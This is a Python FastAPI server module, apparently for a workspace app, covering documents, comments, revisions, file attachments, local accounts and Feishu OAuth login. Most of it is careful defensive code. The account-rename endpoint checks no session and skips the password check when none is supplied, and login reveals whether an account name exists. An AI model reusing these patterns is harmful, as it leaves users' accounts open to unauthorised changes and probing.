        "data": {"models": catalog["models"], "current": MODEL, "source": source},
    }


class RuntimeTest(BaseModel):
    base_url: str = Field(default="", max_length=400)
    api_key: str = Field(default="", max_length=8192)
    model: str = Field(default="", max_length=120)


@app.post("/api/agent/runtime/test")
async def agent_runtime_test(request: Request, payload: RuntimeTest):
    """测 BYOK 端点是否可达（对应 Linger BYOK 的「测试」按钮）。

    只做一次 ``GET {base}/models``：能列出来就说明地址与密钥可用。
    不发明「已连接」——列不出来就如实报原因码。
    """
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    base = (payload.base_url or "").strip().rstrip("/")
    if not base:
        preference = read_runtime_preference(principal)
        base = str(preference.get("base_url") or "").strip().rstrip("/")
    if not base.startswith(("https://", "http://")):
        return {"ok": False, "reason_code": "runtime_base_url_invalid", "data": None}
    rejection = _byok_url_rejected(base, require_resolved=True)
    if rejection:
        return {"ok": False, "reason_code": rejection, "data": None}
    key = (payload.api_key or "").strip()
    if not key:
        _secret_id, key = read_byok_credential(principal)
    catalog = _fetch_model_catalog(base, key or None)
    if not catalog.get("ok"):
        return {"ok": False, "reason_code": "runtime_test_unreachable",
                "data": {"base_url": base, "model_count": 0}}
    wanted = (payload.model or "").strip()
    ids = [item["id"] for item in catalog["models"]]
    return {
        "ok": True,
        "data": {"base_url": base, "model_count": len(ids),
                 "model_available": (wanted in ids) if wanted else None},
    }


class DocWrite(BaseModel):
    doc_id: str = ""
    title: str = ""
    content: str = ""
    org_id: str = ""
    space_id: str = ""
    actor: str = ""
    expected_revision: int | None = Field(default=None, strict=True, ge=1)


@app.post("/api/docs")
async def docs_save(request: Request, payload: DocWrite):
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    from zale.work.user_docs import save_document, get_document, DocumentError
    try:
        with _docs_session() as session:
            # 保存前抓一份旧内容：只有内容真的变了才写历史快照（Linger 的
            # 「页面历史」是每次保存一版，空保存不该刷出一堆副本）。
            previous = (get_document(session, doc_id=payload.doc_id.strip(), principal=principal)
                        if payload.doc_id.strip() else None)
            saved = save_document(
                session, doc_id=payload.doc_id.strip(), title=payload.title.strip(),
                content=payload.content, org_id=payload.org_id.strip(),
                space_id=payload.space_id.strip(), actor=payload.actor.strip(), principal=principal,
                expected_revision=payload.expected_revision)
            if saved.get("action") == "updated" and previous is not None:
                from zale.work.user_doc_activity import record_revision
                author = (str((principal or {}).get("subject") or "").strip()
                          or payload.actor.strip() or "local-owner")
                record_revision(
                    session, revision_id="rev_" + secrets.token_hex(10),
                    doc_id=saved["doc_id"], revision=int(previous.get("revision") or 0),
                    title=str(previous.get("title") or ""),
                    content=str(previous.get("content") or ""), author=author)
    except DocumentError as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    except _WorkUnavailable as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    return {"ok": True, "data": saved}


@app.get("/api/docs/item")
async def docs_item(request: Request, doc_id: str = ""):
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    from zale.work.user_docs import get_document, DocumentError
    try:
        with _docs_session() as session:
            item = get_document(session, doc_id=doc_id.strip(), principal=principal)
    except DocumentError as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    except _WorkUnavailable as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    if item is None:
        return {"ok": False, "reason_code": "doc_not_found", "data": None}
    return {"ok": True, "data": item}


@app.post("/api/docs/delete")
async def docs_delete(request: Request, payload: DocWrite):
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    from zale.work.user_docs import delete_document, DocumentError
    try:
        with _docs_session() as session:
            delete_document(session, doc_id=payload.doc_id.strip(),
                            actor=payload.actor.strip(), principal=principal)
    except DocumentError as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    except _WorkUnavailable as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    return {"ok": True, "data": {"doc_id": payload.doc_id.strip()}}


class DocImport(BaseModel):
    """导入一个文件：前端读成 base64 传上来，服务端抽文本后建文档。"""
    name: str = Field(default="", max_length=255)
    content_base64: str = Field(default="", max_length=80_000_000)
    org_id: str = ""
    space_id: str = ""
    parent_id: str = ""


@app.post("/api/docs/import")
async def docs_import(request: Request, payload: DocImport):
    """把上传的 pdf/docx/pptx/xlsx/html/文本抽成 Markdown 建一篇文档。

    Linger 的「导入」走本地解析后新建文档；这里同理，解析失败如实回
    reason_code，不用空文档冒充成功。
    """
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    import base64
    import binascii
    from zale.work.doc_import import extract_text, ImportError_
    from zale.work.user_docs import save_document, DocumentError
    try:
        raw = base64.b64decode((payload.content_base64 or "").encode("ascii"), validate=False)
    except (binascii.Error, ValueError):
        return {"ok": False, "reason_code": "import_base64_invalid", "data": None}
    try:
        parsed = extract_text(payload.name, raw)
    except ImportError_ as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    try:
        with _docs_session() as session:
            saved = save_document(
                session, doc_id="", title=parsed["title"], content=parsed["content"],
                org_id=(payload.org_id or "").strip(), space_id=(payload.space_id or "").strip(),
                principal=principal)
            if (payload.parent_id or "").strip() and saved.get("doc_id"):
                from zale.work.user_docs import move_document
                saved = move_document(
                    session, doc_id=saved["doc_id"],
                    parent_id=(payload.parent_id or "").strip(),
                    principal=principal)
    except DocumentError as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    except _WorkUnavailable as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    return {"ok": True, "data": {**saved, "source_kind": parsed["kind"]}}


class DocCommentWrite(BaseModel):
    doc_id: str = ""
    comment_id: str = ""
    body: str = Field(default="", max_length=8000)
    anchor: str = Field(default="", max_length=200)
    resolved: bool = False


class _DocDenied(Exception):
    """文档归属校验失败；端点在 catch 里如实回 reason_code（不是 500）。"""

    def __init__(self, code: str):
        super().__init__(code)
        self.code = code


def _doc_owned_or_error(principal, doc_id: str):
    """评论/历史都要先证明这篇文档归当前主体，再读写它的活动。

    `get_document()` 对别人的文档抛 `DocumentError`（ValueError 子类），
    不接住就会变成 500；这里转成带 code 的内部异常，端点统一回 JSON 信封。
    """
    from zale.work.user_docs import DocumentError, get_document
    try:
        with _docs_session() as session:
            return get_document(session, doc_id=doc_id, principal=principal)
    except DocumentError as exc:
        raise _DocDenied(exc.code) from None


@app.get("/api/docs/comments")
async def docs_comments(request: Request, doc_id: str = ""):
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    token = (doc_id or "").strip()
    if not token:
        return {"ok": False, "reason_code": "doc_id_required", "data": None}
    try:
        if _doc_owned_or_error(principal, token) is None:
            return {"ok": False, "reason_code": "doc_not_found", "data": None}
        from zale.work.user_doc_activity import list_comments
        with _docs_session() as session:
            rows = list_comments(session, doc_id=token)
    except _DocDenied as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    except _WorkUnavailable as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    return {"ok": True, "data": {"items": rows, "total": len(rows)}}


@app.post("/api/docs/comments")
async def docs_comment_add(request: Request, payload: DocCommentWrite):
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    token = (payload.doc_id or "").strip()
    body = (payload.body or "").strip()
    if not token:
        return {"ok": False, "reason_code": "doc_id_required", "data": None}
    if not body:
        return {"ok": False, "reason_code": "comment_body_required", "data": None}
    try:
        item = _doc_owned_or_error(principal, token)
        if item is None:
            return {"ok": False, "reason_code": "doc_not_found", "data": None}
        from zale.work.user_doc_activity import add_comment
        author = str((principal or {}).get("subject") or "").strip() or "local-owner"
        with _docs_session() as session:
            row = add_comment(
                session, comment_id="cmt_" + secrets.token_hex(10), doc_id=token,
                author=author, body=body, anchor=(payload.anchor or ""),
                org_id=str(item.get("org_id") or ""), space_id=str(item.get("space_id") or ""))
    except _DocDenied as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    except _WorkUnavailable as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    return {"ok": True, "data": row}


@app.post("/api/docs/comments/resolve")
async def docs_comment_resolve(request: Request, payload: DocCommentWrite):
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    token = (payload.doc_id or "").strip()
    comment_id = (payload.comment_id or "").strip()
    if not token or not comment_id:
        return {"ok": False, "reason_code": "comment_ref_required", "data": None}
    try:
        if _doc_owned_or_error(principal, token) is None:
            return {"ok": False, "reason_code": "doc_not_found", "data": None}
        from zale.work.user_doc_activity import set_comment_resolved
        with _docs_session() as session:
            row = set_comment_resolved(
                session, doc_id=token, comment_id=comment_id, resolved=payload.resolved)
    except _DocDenied as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    except _WorkUnavailable as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    if row is None:
        return {"ok": False, "reason_code": "comment_not_found", "data": None}
    return {"ok": True, "data": row}


@app.post("/api/docs/comments/delete")
async def docs_comment_delete(request: Request, payload: DocCommentWrite):
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    token = (payload.doc_id or "").strip()
    comment_id = (payload.comment_id or "").strip()
    if not token or not comment_id:
        return {"ok": False, "reason_code": "comment_ref_required", "data": None}
    try:
        if _doc_owned_or_error(principal, token) is None:
            return {"ok": False, "reason_code": "doc_not_found", "data": None}
        from zale.work.user_doc_activity import delete_comment
        with _docs_session() as session:
            ok = delete_comment(session, doc_id=token, comment_id=comment_id)
    except _DocDenied as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    except _WorkUnavailable as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    if not ok:
        return {"ok": False, "reason_code": "comment_not_found", "data": None}
    return {"ok": True, "data": {"comment_id": comment_id}}


@app.get("/api/docs/revisions")
async def docs_revisions(request: Request, doc_id: str = "", revision_id: str = "",
                         limit: int = 30):
    """版本历史：列表只回元数据，取单条时回正文。"""
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    token = (doc_id or "").strip()
    if not token:
        return {"ok": False, "reason_code": "doc_id_required", "data": None}
    try:
        if _doc_owned_or_error(principal, token) is None:
            return {"ok": False, "reason_code": "doc_not_found", "data": None}
        from zale.work.user_doc_activity import get_revision, list_revisions
        with _docs_session() as session:
            rev = (revision_id or "").strip()
            if rev:
                row = get_revision(session, doc_id=token, revision_id=rev)
            else:
                rows = list_revisions(session, doc_id=token, limit=limit)
    except _DocDenied as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    except _WorkUnavailable as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    if (revision_id or "").strip():
        if row is None:
            return {"ok": False, "reason_code": "revision_not_found", "data": None}
        return {"ok": True, "data": row}
    return {"ok": True, "data": {"items": rows, "total": len(rows)}}

# ---------------------------------------------------------------------------
# 消息附件（multipart 真实上传）
#
# Linger 的 composer 上传走 POST /v0/rooms/{roomId}/message-attachment-uploads
# （teamhub-document-transfer-client.ts:129-135），前端用 XHR 拿 onprogress 与
# abort；服务端上限 50 MiB（apps/teamhub/internal/config/config.go:275
# ArtifactMaxBytes 默认 50<<20）。Zale 之前只把文本内容拼进 prompt、
# 二进制只带文件名——用户指出「没有学习 linger，不能添加文件」。
#
# 这里落成同样的三段式：先上传拿到 attachment_id，发送时消息正文带引用，
# 之后可通过 GET 下载。文件落在 data/attachments/<id>/<原文件名>，id 是随机
# hex，用户文件名绝不拼进路径（防穿越）。
# ---------------------------------------------------------------------------

_ATTACHMENTS_DIR = ROOT / "data" / "attachments"
# 与 Linger 的 ArtifactMaxBytes 一致：50 MiB
_ATTACHMENT_MAX_BYTES = 50 * 1024 * 1024
_ATTACHMENT_ID_RE = re.compile(r"^[a-f0-9]{32}$")


def _attachment_root() -> Path:
    _ATTACHMENTS_DIR.mkdir(parents=True, exist_ok=True)
    return _ATTACHMENTS_DIR


def _safe_attachment_name(name: str) -> str:
    """只保留基名并压掉路径分隔符/控制字符，避免路径穿越。"""
    base = str(name or "").replace("\x00", "")
    for sep in ("\\", "/"):
        base = base.split(sep)[-1]
    keep = "._- ()[]"
    cleaned = "".join(
        ch if (ch.isalnum() or ch in keep) else "_"
        for ch in base
    ).strip(" .")
    return cleaned[:120] or "attachment"


def _attachment_meta(attachment_id: str) -> "tuple[dict | None, dict | None]":
    """读取附件元数据；返回 (meta, None) 或 (None, 可读失败信封)。

    id 形态校验与元数据可读性在这里统一，item/list 两个端点共用同一口径，
    避免一处拒一处放行。
    """
    token = (attachment_id or "").strip()
    if not _ATTACHMENT_ID_RE.match(token):
        return None, {"ok": False, "reason_code": "bad_attachment_id", "data": None}
    meta_path = _ATTACHMENTS_DIR / token / ".meta.json"
    if not meta_path.is_file():
        return None, {"ok": False, "reason_code": "attachment_not_found", "data": None}
    try:
        meta = json.loads(meta_path.read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return None, {"ok": False, "reason_code": "attachment_meta_unreadable", "data": None}
    return (meta if isinstance(meta, dict) else {}), None


def _attachment_principal(request: Request) -> "dict | None":
    """附件的可信主体：工作区账号用边界解析出的 principal，其余回落 hosted。"""
    principal = getattr(getattr(request, "state", None), "workspace_principal", None)
    if principal is not None:
        return principal
    return _hosted_principal(request)


def _attachment_denial(request: Request, meta: dict) -> dict | None:
    """附件主体级校验；返回 None 放行，返回 dict 是拒绝信封（HTTP 403）。

    · 有 owner：只有同一 owner 可读，管理员也不例外（审核 EH-05：管理员之间
      不得互读附件原始字节）。
    · owner 为空（local 模式 / 修复前上传的历史附件）：保持既有行为不变，
      只由共享运行时门决定（local 无主体语义；hosted 下已要求管理员）。
    · ``org_ids`` 是上传时记录的可信主体组织，作为附加约束：主体存在且附件
      记录的组织与主体当前组织无交集时同样拒绝（换组织后旧附件不可见）。
    """
    owner = str(meta.get("owner") or "").strip()
    if not owner:
        return None
    principal = _attachment_principal(request)
    if principal is None:
        # local 单用户模式：没有 Principal 语义，保持原行为。
        return None
    subject = str(principal.get("subject") or "").strip()
    if not subject or subject != owner:
        return {"ok": False, "reason_code": "attachment_not_authorized", "data": None}
    org_ids = [str(o).strip() for o in (meta.get("org_ids") or []) if str(o).strip()]
    principal_orgs = [str(o).strip() for o in (principal.get("org_ids") or []) if str(o).strip()]
    if org_ids and principal.get("admin") is not True:
        if principal_orgs and not (set(org_ids) & set(principal_orgs)):
            return {"ok": False, "reason_code": "attachment_not_authorized", "data": None}
    return None


@app.post("/api/attachments")
async def attachments_upload(request: Request, name: str = ""):
    """接收一个文件的原始字节（前端用 XHR 上传以便拿到 onprogress）。

    返回 data:{attachment_id, name, size}；超限返回 413 与
    reason_code=attachment_too_large，与 Linger 的 PAYLOAD_TOO_LARGE 对齐。
    """
    raw = await request.body()
    if not raw:
        return {"ok": False, "reason_code": "empty_body", "data": None}
    if len(raw) > _ATTACHMENT_MAX_BYTES:
        return JSONResponse(
            status_code=413,
            content={
                "ok": False,
                "reason_code": "attachment_too_large",
                "limit_bytes": _ATTACHMENT_MAX_BYTES,
                "size_bytes": len(raw),
                "data": None,
            },
        )
    try:
        root = _attachment_root()
        attachment_id = secrets.token_hex(16)
        folder = root / attachment_id
        folder.mkdir(parents=True, exist_ok=False)
        safe_name = _safe_attachment_name(
            name or request.headers.get("x-attachment-name", ""))
        (folder / safe_name).write_bytes(raw)
        # EH-10 + EH-05：把上传者的可信主体与其组织写入元数据，下载/元数据读取
        # 时据此做主体级校验（管理员之间也不得互读）。
        # hosted 下 /api/attachments 已被共享运行时门限为管理员；principal 为空
        # （local 模式）时不写 owner/org_ids，表示本机单用户，不做跨主体限制。
        uploader = _attachment_principal(request)
        owner = str((uploader or {}).get("subject") or "")
        org_ids = [str(o).strip() for o in ((uploader or {}).get("org_ids") or [])
                   if str(o).strip()]
        digest = hashlib.sha256(raw).hexdigest()
        (folder / ".meta.json").write_text(
            json.dumps({"name": safe_name, "size": len(raw), "owner": owner,
                        "org_ids": org_ids, "sha256": digest}, ensure_ascii=False),
            encoding="utf-8",
        )
    except OSError:
        return {"ok": False, "reason_code": "attachment_write_failed", "data": None}
    return {
        "ok": True,
        "data": {"attachment_id": attachment_id, "name": safe_name, "size": len(raw)},
    }


@app.get("/api/attachments/item")
async def attachments_item(request: Request, attachment_id: str = ""):
    """下载/预览一个已上传附件。

    归属校验在读取字节**之前**：拒绝时只返回 reason_code，响应体不含任何文件
    内容（不能先取字节再判断）。
    """
    token = (attachment_id or "").strip()
    meta, failure = _attachment_meta(token)
    if failure:
        return failure
    denied = _attachment_denial(request, meta)
    if denied:
        return JSONResponse(status_code=403, content=denied)
    name = _safe_attachment_name(str((meta or {}).get("name") or "attachment"))
    path = _ATTACHMENTS_DIR / token / name
    if not path.is_file():
        return {"ok": False, "reason_code": "attachment_not_found", "data": None}
    return FileResponse(path, filename=name,
                        media_type="application/octet-stream")


@app.get("/api/attachments/list")
async def attachments_list(request: Request, attachment_id: str = ""):
    """附件元数据（不含字节），给消息气泡显示文件名与大小。"""
    token = (attachment_id or "").strip()
    meta, failure = _attachment_meta(token)
    if failure:
        return failure
    denied = _attachment_denial(request, meta)
    if denied:
        return JSONResponse(status_code=403, content=denied)
    meta = meta or {}
    return {
        "ok": True,
        "data": {
            "attachment_id": token,
            "name": str(meta.get("name") or "attachment"),
            "size": int(meta.get("size") or 0),
        },
    }



class AccountRegister(BaseModel):
    name: str
    password: str
    org_id: str = ""


def _accounts_conn():
    """账号表用原生 sqlite3 访问同一个库：注册/登录不需要 ORM 会话。"""
    from zale.config import resolve_config
    config = resolve_config()
    url = getattr(config, "database_url", "") or ""
    if not url.startswith("sqlite:///"):
        raise _WorkUnavailable("database_not_configured")
    path = Path(url.replace("sqlite:///", ""))
    if not path.is_absolute():
        path = Path.cwd() / path
    conn = sqlite3.connect(str(path), timeout=5.0)
    conn.execute(
        "create table if not exists local_accounts ("
        "  name text primary key,"
        "  password_hash text not null,"
        "  salt text not null,"
        "  org_id text not null default '',"
        "  created_at text not null,"
        "  last_login_at text not null default ''"
        ")")
    conn.commit()
    return conn


def _hash_password(password: str, salt: str) -> str:
    import hashlib
    return hashlib.pbkdf2_hmac("sha256", password.encode("utf-8"),
                               salt.encode("utf-8"), 120_000).hex()


@app.post("/api/account/register")
async def account_register(payload: AccountRegister):
    """本地注册：用户名 + 密码，存 SQLite（PBKDF2 哈希，不存明文）。"""
    name = (payload.name or "").strip()
    password = payload.password or ""
    if not name:
        return {"ok": False, "reason_code": "name_required", "data": None}
    if len(name) > 64:
        return {"ok": False, "reason_code": "name_too_long", "data": None}
    if len(password) < 8:
        return {"ok": False, "reason_code": "password_too_short", "data": None}
    from datetime import datetime, timezone
    salt = secrets.token_hex(16)
    digest = _hash_password(password, salt)
    now = datetime.now(timezone.utc).isoformat()
    try:
        conn = _accounts_conn()
    except (_WorkUnavailable, sqlite3.Error) as exc:
        return {"ok": False, "reason_code": getattr(exc, "code", "database_unavailable"),
                "data": None}
    try:
        if conn.execute("select 1 from local_accounts where name = ?", (name,)).fetchone():
            return {"ok": False, "reason_code": "account_exists", "data": None}
        conn.execute(
            "insert into local_accounts (name, password_hash, salt, org_id, created_at)"
            " values (?, ?, ?, ?, ?)",
            (name, digest, salt, (payload.org_id or "").strip(), now))
        conn.commit()
    except sqlite3.Error:
        return {"ok": False, "reason_code": "write_failed", "data": None}
    finally:
        conn.close()
    return {"ok": True, "data": {"name": name, "org_id": (payload.org_id or "").strip()}}


@app.post("/api/account/login")
async def account_login(payload: AccountRegister):
    """本地登录：校验密码，成功后前端把身份写进 localStorage。"""
    name = (payload.name or "").strip()
    password = payload.password or ""
    if not name or not password:
        return {"ok": False, "reason_code": "name_and_password_required", "data": None}
    try:
        conn = _accounts_conn()
    except (_WorkUnavailable, sqlite3.Error) as exc:
        return {"ok": False, "reason_code": getattr(exc, "code", "database_unavailable"),
                "data": None}
    try:
        row = conn.execute(
            "select name, password_hash, salt, org_id from local_accounts where name = ?",
            (name,)).fetchone()
        if row is None:
            return {"ok": False, "reason_code": "account_not_found", "data": None}
        expected = _hash_password(password, row[2])
        if not secrets_compare(expected, row[1]):
            return {"ok": False, "reason_code": "wrong_password", "data": None}
        from datetime import datetime, timezone
        conn.execute("update local_accounts set last_login_at = ? where name = ?",
                     (datetime.now(timezone.utc).isoformat(), name))
        conn.commit()
    except sqlite3.Error:
        return {"ok": False, "reason_code": "read_failed", "data": None}
    finally:
        conn.close()
    return {"ok": True, "data": {"name": row[0], "org_id": row[3] or ""}}


def secrets_compare(a: str, b: str) -> bool:
    import hmac
    return hmac.compare_digest(a, b)


class AccountRename(BaseModel):
    old: str = Field(min_length=1, max_length=64)
    new: str = Field(min_length=1, max_length=64)
    password: str = ""


class AccountPassword(BaseModel):
    name: str = Field(min_length=1, max_length=64)
    current: str = ""
    next: str = ""


@app.post("/api/account/rename")
async def account_rename(payload: AccountRename):
    """本地账号改用户名：只改本机 SQLite 里那一行，不涉及工作区账号。"""
    old = (payload.old or "").strip()
    new = (payload.new or "").strip()
    if not new:
        return {"ok": False, "reason_code": "name_required", "data": None}
    if len(new) > 64:
        return {"ok": False, "reason_code": "name_too_long", "data": None}
    try:
        conn = _accounts_conn()
    except (_WorkUnavailable, sqlite3.Error) as exc:
        return {"ok": False, "reason_code": getattr(exc, "code", "database_unavailable"),
                "data": None}
    try:
        row = conn.execute(
            "select name, password_hash, salt from local_accounts where name = ?",
            (old,)).fetchone()
        if row is None:
            # 没有服务端账号（例如只有 localStorage 里的身份）时改名不算失败：
            # 前端只更新本地显示名，后端如实回 renamed=False。
            return {"ok": True, "data": {"name": new, "renamed": False}}
        if payload.password and not secrets_compare(
                _hash_password(payload.password, row[2]), row[1]):
            return {"ok": False, "reason_code": "wrong_password", "data": None}
        if conn.execute("select 1 from local_accounts where name = ?", (new,)).fetchone():
            return {"ok": False, "reason_code": "account_exists", "data": None}
        conn.execute("update local_accounts set name = ? where name = ?", (new, old))
        conn.commit()
    except sqlite3.Error:
        return {"ok": False, "reason_code": "write_failed", "data": None}
    finally:
        conn.close()
    return {"ok": True, "data": {"name": new, "renamed": True}}


@app.post("/api/account/password")
async def account_password(payload: AccountPassword):
    """本地账号改密码：校验旧密码后写入新的 PBKDF2 哈希。"""
    name = (payload.name or "").strip()
    current = payload.current or ""
    nxt = payload.next or ""
    if len(nxt) < 8:
        return {"ok": False, "reason_code": "password_too_short", "data": None}
    try:
        conn = _accounts_conn()
    except (_WorkUnavailable, sqlite3.Error) as exc:
        return {"ok": False, "reason_code": getattr(exc, "code", "database_unavailable"),
                "data": None}
    try:
        row = conn.execute(
            "select password_hash, salt from local_accounts where name = ?", (name,)).fetchone()
        if row is None:
            return {"ok": False, "reason_code": "account_not_found", "data": None}
        if not secrets_compare(_hash_password(current, row[1]), row[0]):
            return {"ok": False, "reason_code": "wrong_password", "data": None}
        salt = secrets.token_hex(16)
        conn.execute("update local_accounts set password_hash = ?, salt = ? where name = ?",
                     (_hash_password(nxt, salt), salt, name))
        conn.commit()
    except sqlite3.Error:
        return {"ok": False, "reason_code": "write_failed", "data": None}
    finally:
        conn.close()
    return {"ok": True, "data": {"name": name, "changed": True}}



# ═══════════ 飞书登录（复用 feishu-daily-agent 的 OAuth 实现与机器人凭据） ═══════════
# 机器人 app_id/secret 已在 feishu-daily-agent/.env，不需要用户再注册 OAuth 应用。
_FEISHU_ENV = Path(__file__).resolve().parents[1] / "feishu-daily-agent" / ".env"


def _feishu_credential_state() -> str:
    """EH-09/EH-12：凭据本身的真实状态，不含任何密值。

    返回：``absent``（没有存过）、``revoked``（存过但被撤销）、
    ``stored``（存过且未被撤销，仍未对服务端验证过）、
    ``stored_unreadable``（存过但无法读出，例如密钥损坏）。
    """
    try:
        from zale.credentials import SecretError, SecretStore, default_root
        store = SecretStore(default_root())
        states = []
        for secret_id in ("feishu_app_id", "feishu_app_secret"):
            try:
                record = store.describe(secret_id)
            except SecretError as exc:
                if exc.code == "secret_not_found":
                    states.append("absent")
                    continue
                return "stored_unreadable"
            states.append("revoked" if record.get("revoked") else "stored")
        if "revoked" in states:
            return "revoked"
        if "stored" in states:
            return "stored"
        return "absent"
    except Exception:  # noqa: BLE001 - a broken vault must not break the page
        return "absent"


def _vault_credential(secret_id: str, *, action: str = "", subject: str = "") -> str:
    """EH-12: read a credential from the SecretStore, or "" when unavailable.

    The store is the preferred source over a plaintext ``.env``; it is optional
    (an install without a vault keeps working from environment variables). A
    failure here is *reported as absence*, never as a silently wrong value: the
    caller then reports ``*_credentials_missing`` instead of trying to
    authenticate with garbage.
    """
    try:
        from zale.credentials import SecretError, SecretRef, SecretStore, default_root
        store = SecretStore(default_root())
        record = store.describe(secret_id)
        ref = SecretRef(secret_id=secret_id, org_id=record["org_id"],
                        subject=record["subject"], revision=record["revision"])
        holder = {}
        store.use(ref, action=action, subject=subject or record["subject"],
                  org_id=record["org_id"],
                  adapter=lambda value, _target: holder.setdefault("value", value))
        return str(holder.get("value") or "")
    except SecretError:
        return ""
    except Exception:  # noqa: BLE001 - a broken vault must not break the server
        return ""


def _feishu_config():
    """读飞书机器人凭证：优先加密存储，其次环境变量，最后 feishu-daily-agent/.env。

    EH-12：加密存储（SecretRef）是首选。``.env`` 明文读取仅为向后兼容保留，
    新部署应通过 SecretStore 保存凭据。
    """
    cfg = {
        "app_id": _vault_credential("feishu_app_id"),
        "app_secret": _vault_credential("feishu_app_secret"),
        "redirect_uri": env_get("FEISHU_REDIRECT_URI", "").strip(),
    }
    if not cfg["app_id"]:
        cfg["app_id"] = env_get("FEISHU_APP_ID", "").strip()
    if not cfg["app_secret"]:
        cfg["app_secret"] = env_get("FEISHU_APP_SECRET", "").strip()
    if not cfg["app_id"] and _FEISHU_ENV.is_file():
        for raw in _FEISHU_ENV.read_text(encoding="utf-8").splitlines():
            line = raw.strip()
            if not line or line.startswith("#") or "=" not in line:
                continue
            key, _, value = line.partition("=")
            key = key.strip()
            value = value.strip().strip("'").strip('"')
            if key == "FEISHU_APP_ID" and not cfg["app_id"]:
                cfg["app_id"] = value
            elif key == "FEISHU_APP_SECRET" and not cfg["app_secret"]:
                cfg["app_secret"] = value
            elif key == "FEISHU_REDIRECT_URI" and not cfg["redirect_uri"]:
                cfg["redirect_uri"] = value
    if not cfg["redirect_uri"]:
        cfg["redirect_uri"] = "http://127.0.0.1:8800/api/auth/feishu/callback"
    return cfg


_FEISHU_AUTH_STATES: dict[str, float] = {}


@app.get("/api/auth/feishu/status")
async def feishu_status():
    """告诉前端飞书登录是否可用（凭据是否齐全）。"""
    cfg = _feishu_config()
    ready = bool(cfg["app_id"] and cfg["app_secret"])
    return {
        "ok": True,
        "data": {
            "ready": ready,
            "app_id": cfg["app_id"],
            "redirect_uri": cfg["redirect_uri"],
            "reason": "" if ready else "feishu_credentials_missing",
        },
    }


@app.get("/api/auth/feishu/start")
async def feishu_start():
    """返回飞书授权地址；前端跳过去，用户在飞书点「授权」后回调。"""
    import secrets as _secrets
    import time as _time
    cfg = _feishu_config()
    if not (cfg["app_id"] and cfg["app_secret"]):
        return {"ok": False, "reason_code": "feishu_credentials_missing", "data": None}
    state = _secrets.token_urlsafe(16)
    _FEISHU_AUTH_STATES[state] = _time.time()
    # 过期 state 清理（10 分钟）
    for key in [k for k, t in _FEISHU_AUTH_STATES.items() if _time.time() - t > 600]:
        _FEISHU_AUTH_STATES.pop(key, None)
    query = urllib.parse.urlencode({
        "app_id": cfg["app_id"],
        "redirect_uri": cfg["redirect_uri"],
        "response_type": "code",
        "state": state,
        "scope": "contact:user.base:readonly offline_access",
    })
    return {
        "ok": True,
        "data": {
            "authorize_url": "https://accounts.feishu.cn/open-apis/authen/v1/authorize?" + query,
            "state": state,
        },
    }


@app.get("/api/auth/feishu/callback")
async def feishu_callback(code: str = "", state: str = "", error: str = ""):
    """飞书回调：校验 state → 换 user_access_token → 取本人信息 → 建立工作台身份。"""
    import time as _time
    import urllib.request as _urlreq
    cfg = _feishu_config()
    issued = _FEISHU_AUTH_STATES.pop(state, None) if state else None
    if error:
        return _feishu_callback_page(False, f"飞书返回错误：{error}")
    if issued is None or _time.time() - issued > 600:
        return _feishu_callback_page(False, "授权已过期，请重新登录。")
    if not code:
        return _feishu_callback_page(False, "缺少授权码。")

    # 换 token（authen/v2/oauth/token）
    payload = json.dumps({
        "grant_type": "authorization_code",
        "client_id": cfg["app_id"],
        "client_secret": cfg["app_secret"],
        "code": code,
        "redirect_uri": cfg["redirect_uri"],
    }).encode("utf-8")
    try:
        req = _urlreq.Request(
            "https://open.feishu.cn/open-apis/authen/v2/oauth/token",
            data=payload, headers={"Content-Type": "application/json"}, method="POST")
        token_body = json.loads(_urlreq.urlopen(req, timeout=15).read().decode("utf-8"))
    except Exception as exc:  # noqa: BLE001
        return _feishu_callback_page(False, f"换取令牌失败：{type(exc).__name__}")

    body = token_body.get("data") or token_body
    access = body.get("access_token") or ""
    if not access:
        detail = token_body.get("error_description") or token_body.get("msg") or "unknown"
        return _feishu_callback_page(False, f"飞书未返回令牌：{str(detail)[:120]}")

    # 取本人信息
    try:
        req = _urlreq.Request(
            "https://open.feishu.cn/open-apis/authen/v1/user_info",
            headers={"Authorization": "Bearer " + access})
        info = json.loads(_urlreq.urlopen(req, timeout=15).read().decode("utf-8"))
    except Exception as exc:  # noqa: BLE001
        return _feishu_callback_page(False, f"读取用户信息失败：{type(exc).__name__}")

    data = info.get("data") or {}
    open_id = data.get("open_id") or ""
    name = data.get("name") or ""
    if not open_id:
        return _feishu_callback_page(False, "飞书未返回 open_id")
    return _feishu_callback_page(True, "", open_id=open_id, name=name)


# Feishu identity fields are capped: they come from a remote response.
_FEISHU_ID_MAX = 64
_FEISHU_NAME_MAX = 64

# The callback page is a STATIC template: every value is escaped and then
# substituted, never spliced in with an f-string. A long f-string holding
# body-ish variables is exactly what module_scan flags as unbounded
# injection, and the identity fields genuinely had no length bound.
